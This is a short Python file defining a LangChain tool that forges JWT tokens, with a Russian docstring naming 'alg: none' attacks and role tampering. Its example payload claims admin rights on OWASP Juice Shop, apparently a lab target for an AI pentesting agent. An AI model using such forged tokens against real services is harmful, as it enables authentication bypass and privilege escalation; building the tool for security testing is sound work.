import jwt
import json
from langchain.tools import tool


@tool
def forge_jwt_token(payload_json: str, secret: str = "", algorithm: str = "HS256"):
    """
    Создает или подделывает JWT токен для тестирования уязвимостей аутентификации.
    Идеально подходит для атак типа "alg: none" или подмены ролей в токене.
    
    payload_json - cтрока JSON с данными, которые должны быть внутри токена. 
                например: '{"data": {"email": "admin@juice-sh.op", "role": "admin"}}'
    secret - секретный ключ для подписи. Если algorithm="none", оставьте пустым.
    algorithm - алгоритм подписи (HS256, RS256, none). По умолчанию HS256.
    
    Возвращает: Готовую строку JWT токена или сообщение об ошибке.
    """
    try:
        payload = json.loads(payload_json)
    
        signing_key = secret if algorithm.lower() != "none" else ""

        if algorithm.lower() == "none":
            token = jwt.encode(payload, signing_key, algorithm="none")
        else:
            token = jwt.encode(payload, signing_key, algorithm=algorithm)
            
        return f"Успешно создан токен:\n{token}"
        
    except json.JSONDecodeError:
        return "Ошибка: payload_json должен быть валидной JSON-строкой."
    except Exception as e:
        return f"Ошибка создания токена: {e}"